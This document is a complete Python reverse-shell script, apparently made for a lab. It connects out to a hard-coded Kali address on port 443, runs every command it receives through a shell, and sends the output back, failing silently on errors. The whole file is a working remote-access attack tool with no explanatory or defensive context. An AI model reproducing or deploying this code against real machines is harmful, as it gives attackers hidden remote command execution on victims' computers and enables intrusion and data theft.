import socket
import subprocess
import os
 
# Kali IP address
KALI_IP = "192.168.1.204"
PORT = 443
 
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
 
try:
    s.connect((KALI_IP, PORT))
    
    # Send a message to Kali to know it worked
    s.send(b"[*] Connection Established from Windows!\n")
 
    while True:
        # Receive the command from Kali machine
        data = s.recv(1024)
        if len(data) > 0:
            # Execute the command and get the output
            proc = subprocess.Popen(data.decode("utf-8"), shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
            stdout_value = proc.stdout.read() + proc.stderr.read()
            # Send the result back to Kali
            s.send(stdout_value)
            
except Exception as e:
    pass # Silently fail
finally:
    s.close()